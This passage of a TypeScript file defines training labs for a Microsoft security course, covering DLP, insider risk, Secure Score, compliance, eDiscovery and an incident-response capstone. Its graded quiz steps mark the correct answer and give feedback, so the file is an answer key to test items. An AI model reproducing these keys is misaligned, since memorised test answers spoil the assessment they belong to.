    objectives: ['Understand DLP concepts', 'Create DLP policies', 'Configure sensitive info types', 'Handle DLP incidents'],
    prerequisites: ['lab-m214-sensitivity-labels'],
    passingScore: 75,
    tags: ['purview', 'dlp', 'compliance', 'sc-400'],
    steps: [
      { id: 0, phase: 'concept', title: 'Data Loss Prevention', instruction: 'DLP detects and prevents sensitive data exfiltration. Works across email, Teams, SharePoint, endpoints. Detects: credit cards, PII, custom patterns. Actions: warn, block, encrypt.', learningOutcome: 'Understand DLP', terminalOutput: ['[DLP] Policies active: 8', '[DLP] Matches (24h): 847', '[DLP] Blocked actions: 23'] },
      { id: 1, phase: 'hands_on', title: 'Prevent Credit Card Sharing', instruction: 'Create policy: Block emails containing more than 5 credit card numbers to external recipients. What action for 1-5 cards?', validation: { type: 'select', options: [{ id: 'warn', label: 'Warn user but allow with justification', isCorrect: true }, { id: 'block', label: 'Block all credit card sharing', isCorrect: false }], feedback: { correct: 'Correct! Low volume might be legitimate business. Warn and require justification.', incorrect: 'Proportional response: warn for low volume, block for high volume.' } }, learningOutcome: 'Design proportional DLP' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You implemented DLP policies.', learningOutcome: 'Mastered DLP', terminalOutput: ['[LAB] LAB COMPLETE: DLP Policies', '[LAB] Achievement: Data Protector 🛡️'] }
    ]
  }
];

export const module216Labs: LabDefinition[] = [
  {
    id: 'lab-m216-insider-risk',
    title: 'Insider Risk Management',
    description: 'Detect and respond to insider threats using Microsoft Purview Insider Risk Management.',
    moduleId: 216,
    difficulty: 'advanced',
    duration: 45,
    objectives: ['Understand insider risk indicators', 'Configure insider risk policies', 'Investigate insider alerts', 'Balance privacy and security'],
    prerequisites: ['lab-m215-dlp-policies'],
    passingScore: 80,
    tags: ['purview', 'insider-risk', 'compliance', 'sc-400'],
    steps: [
      { id: 0, phase: 'concept', title: 'Insider Threats', instruction: 'Insiders cause 60% of data breaches. Types: malicious (theft), negligent (mistakes), compromised (credentials stolen). Indicators: unusual downloads, resignation + data access, after-hours activity.', learningOutcome: 'Understand insider risk', terminalOutput: ['[IRM] Insider Risk Management', '[IRM] Alerts (30d): 12', '[IRM] Policy templates: Departing employee, Data theft, Policy violations'] },
      { id: 1, phase: 'hands_on', title: 'Departing Employee Risk', instruction: 'Employee gave 2-week notice. HR flagged. What signals should IRM monitor?', validation: { type: 'select', options: [{ id: 'all', label: 'Increased downloads, cloud uploads, USB activity, email to personal accounts', isCorrect: true }, { id: 'downloads', label: 'Just download volume', isCorrect: false }], feedback: { correct: 'Correct! Multiple exfiltration vectors. Monitor all data movement channels.', incorrect: 'Employees can exfiltrate via multiple channels. Monitor comprehensively.' } }, learningOutcome: 'Identify insider risk indicators' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You configured insider risk management.', learningOutcome: 'Mastered insider risk', terminalOutput: ['[LAB] LAB COMPLETE: Insider Risk', '[LAB] Achievement: Insider Investigator 🔎'] }
    ]
  }
];

// ============================================================================
// STAGE 5: GOVERNANCE & COMPLIANCE (Modules 217-220)
// ============================================================================

export const module217Labs: LabDefinition[] = [
  {
    id: 'lab-m217-secure-score',
    title: 'Microsoft Secure Score',
    description: 'Assess and improve security posture using Microsoft Secure Score recommendations.',
    moduleId: 217,
    difficulty: 'beginner',
    duration: 30,
    objectives: ['Understand Secure Score', 'Review improvement actions', 'Prioritize security investments', 'Track score over time'],
    prerequisites: [],
    passingScore: 70,
    tags: ['secure-score', 'posture', 'compliance', 'sc-900'],
    steps: [
      { id: 0, phase: 'concept', title: 'Security Posture Measurement', instruction: 'Secure Score measures your security posture as a percentage. Higher = more secure. Recommendations improve score. Compare to industry benchmarks.', learningOutcome: 'Understand Secure Score', terminalOutput: ['[SCORE] Microsoft Secure Score: 72%', '[SCORE] Industry average: 65%', '[SCORE] Improvement actions: 45 available'] },
      { id: 1, phase: 'hands_on', title: 'Prioritize Actions', instruction: 'Available actions:\n• Enable MFA for admins (+9 points)\n• Block legacy auth (+5 points)\n• Configure DLP (+3 points)\n\nWhich gives best security ROI?', validation: { type: 'select', options: [{ id: 'mfa', label: 'MFA for admins - highest impact for identity security', isCorrect: true }, { id: 'all', label: 'Do all at once', isCorrect: false }], feedback: { correct: 'Correct! MFA for admins has highest impact. Do it first.', incorrect: 'Prioritize by impact. MFA for admins is the highest value.' } }, learningOutcome: 'Prioritize security improvements' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You improved security posture using Secure Score.', learningOutcome: 'Mastered Secure Score', terminalOutput: ['[LAB] LAB COMPLETE: Secure Score', '[LAB] Achievement: Posture Improver 📈'] }
    ]
  }
];

export const module218Labs: LabDefinition[] = [
  {
    id: 'lab-m218-compliance-manager',
    title: 'Compliance Manager and Assessments',
    description: 'Use Compliance Manager to assess and improve regulatory compliance.',
    moduleId: 218,
    difficulty: 'intermediate',
    duration: 40,
    objectives: ['Navigate Compliance Manager', 'Understand compliance score', 'Run assessments', 'Track improvement actions'],
    prerequisites: [],
    passingScore: 75,
    tags: ['compliance', 'grc', 'assessment', 'sc-900'],
    steps: [
      { id: 0, phase: 'concept', title: 'Compliance Automation', instruction: 'Compliance Manager automates regulatory assessments. Supports 350+ regulations. Shows compliance score. Tracks Microsoft actions vs customer actions.', learningOutcome: 'Understand Compliance Manager', terminalOutput: ['[COMPLIANCE] Compliance Score: 68%', '[COMPLIANCE] Assessments: ISO 27001, GDPR, HIPAA', '[COMPLIANCE] Improvement actions: 89 available'] },
      { id: 1, phase: 'hands_on', title: 'ISO 27001 Assessment', instruction: 'ISO 27001 assessment shows: 60% complete. Major gaps in A.12 (Operations security). What\'s the first step?', validation: { type: 'select', options: [{ id: 'review', label: 'Review improvement actions for A.12 and assign owners', isCorrect: true }, { id: 'ignore', label: 'Focus on highest score areas first', isCorrect: false }], feedback: { correct: 'Correct! Address gaps. Assign owners to improvement actions.', incorrect: 'Address gaps, not strengths. A.12 needs attention.' } }, learningOutcome: 'Act on compliance assessments' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You used Compliance Manager for regulatory assessment.', learningOutcome: 'Mastered Compliance Manager', terminalOutput: ['[LAB] LAB COMPLETE: Compliance Manager', '[LAB] Achievement: Compliance Navigator ⚖️'] }
    ]
  }
];

export const module219Labs: LabDefinition[] = [
  {
    id: 'lab-m219-audit-eDiscovery',
    title: 'Audit and eDiscovery',
    description: 'Use audit logs and eDiscovery for investigation and legal compliance.',
    moduleId: 219,
    difficulty: 'intermediate',
    duration: 45,
    objectives: ['Search unified audit log', 'Create eDiscovery cases', 'Place legal holds', 'Export content for investigation'],
    prerequisites: [],
    passingScore: 75,
    tags: ['audit', 'ediscovery', 'legal', 'sc-400'],
    steps: [
      { id: 0, phase: 'concept', title: 'Audit and Legal Response', instruction: 'Unified audit log captures 500+ activity types. eDiscovery finds content for legal cases. Legal hold preserves content from deletion. Essential for compliance and litigation.', learningOutcome: 'Understand audit and eDiscovery', terminalOutput: ['[AUDIT] Audit log retention: 180 days', '[AUDIT] Activities tracked: 500+', '[EDISCOVERY] Active cases: 3'] },
      { id: 1, phase: 'hands_on', title: 'Investigate Data Access', instruction: 'Legal asks: Who accessed the "Project X" folder in last 90 days? Which audit activities to search?', validation: { type: 'select', options: [{ id: 'file', label: 'FileAccessed and FileModified activities in SharePoint', isCorrect: true }, { id: 'signin', label: 'Sign-in logs', isCorrect: false }], feedback: { correct: 'Correct! File access activities show who accessed specific content.', incorrect: 'File access, not sign-in. Search SharePoint file activities.' } }, learningOutcome: 'Search audit logs effectively' },
      { id: 2, phase: 'takeaway', title: 'Lab Complete', instruction: 'You used audit and eDiscovery for investigation.', learningOutcome: 'Mastered audit and eDiscovery', terminalOutput: ['[LAB] LAB COMPLETE: Audit and eDiscovery', '[LAB] Achievement: Digital Investigator 🔍'] }
    ]
  }
];

export const module220Labs: LabDefinition[] = [
  {
    id: 'lab-m220-capstone',
    title: 'Microsoft Security Capstone',
    description: 'Apply all Microsoft Security skills in a comprehensive incident response scenario.',
    moduleId: 220,
    difficulty: 'advanced',
    duration: 60,
    objectives: ['Investigate multi-stage attack', 'Use all Defender products', 'Apply compliance requirements', 'Document and report findings'],
    prerequisites: ['lab-m209-xdr-incident', 'lab-m213-threat-hunting', 'lab-m216-insider-risk'],
    passingScore: 85,
    tags: ['capstone', 'incident-response', 'comprehensive', 'sc-200'],
    steps: [
      { id: 0, phase: 'concept', title: 'Enterprise Incident', instruction: 'Full incident response exercise. Phishing → credential theft → data exfiltration. Use: Defender XDR, Sentinel, Purview. Report: timeline, impact, recommendations.', learningOutcome: 'Apply all skills together', terminalOutput: ['[CAPSTONE] Incident Simulation', '[CAPSTONE] Attack stages: Initial access → Credential access → Exfiltration', '[CAPSTONE] Tools available: Full Microsoft Security stack'] },
      { id: 1, phase: 'hands_on', title: 'Investigate and Respond', instruction: 'CFO received phishing. Credentials stolen. Attacker accessed financial reports. What\'s the investigation priority?', validation: { type: 'select', options: [{ id: 'contain', label: 'Contain: Disable account, isolate device. Then investigate scope.', isCorrect: true }, { id: 'evidence', label: 'Gather evidence first', isCorrect: false }], feedback: { correct: 'Correct! Contain first to stop ongoing damage, then investigate.', incorrect: 'Active attack = contain first. Evidence gathering comes after containment.' } }, learningOutcome: 'Execute incident response' },
      { id: 2, phase: 'interpret', title: 'Compliance Impact', instruction: 'Financial reports accessed. Attacker IP: foreign country. GDPR and CERT-In implications. What must you do?', validation: { type: 'select', options: [{ id: 'notify', label: 'Report to CERT-In within 6 hours and assess GDPR breach notification', isCorrect: true }, { id: 'internal', label: 'Internal investigation only', isCorrect: false }], feedback: { correct: 'Correct! CERT-In 6-hour reporting. GDPR 72-hour if personal data affected.', incorrect: 'Regulatory reporting is mandatory. CERT-In requires 6-hour notification.' } }, learningOutcome: 'Apply compliance requirements' },
      { id: 3, phase: 'takeaway', title: 'Course Complete', instruction: 'Congratulations! You completed Microsoft Security Certification course.\n\nYou mastered:\n✓ Entra ID and Zero Trust\n✓ Microsoft Defender suite\n✓ Microsoft Sentinel SIEM/SOAR\n✓ Microsoft Purview data protection\n✓ Compliance and governance', learningOutcome: 'Completed MS Security certification course', terminalOutput: ['[CAPSTONE] =============================================', '[CAPSTONE] COURSE COMPLETE: Microsoft Security Certification', '[CAPSTONE] =============================================', '[CAPSTONE] 🏆 Achievement Unlocked: Microsoft Security Expert', '[CAPSTONE] Ready for: SC-200, SC-300, SC-400, AZ-500'] }
    ]
  }
];

// ============================================================================
// EXPORT ALL MSEC LABS
// ============================================================================

export const allMSECLabs: LabDefinition[] = [
  ...module201Labs,
  ...module202Labs,
  ...module203Labs,
  ...module204Labs,
  ...module205Labs,
  ...module206Labs,
  ...module207Labs,
  ...module208Labs,
  ...module209Labs,
  ...module210Labs,
  ...module211Labs,
  ...module212Labs,
  ...module213Labs,
  ...module214Labs,
  ...module215Labs,
  ...module216Labs,
  ...module217Labs,
  ...module218Labs,
  ...module219Labs,
  ...module220Labs
];

export default allMSECLabs;
